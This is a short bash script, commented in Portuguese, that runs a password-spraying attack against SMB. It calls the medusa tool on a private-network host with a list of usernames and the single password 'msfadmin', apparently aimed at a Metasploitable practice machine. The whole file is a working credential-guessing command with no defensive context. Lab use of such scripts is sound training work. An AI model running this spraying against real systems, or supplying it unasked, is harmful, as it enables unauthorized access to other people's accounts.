#!/bin/bash
# Script para Password Spraying em SMB
echo "Iniciando Password Spraying SMB..."
medusa -h 192.168.56.102 -U wordlists/smb_users.txt -p msfadmin -M smbnt -t 2
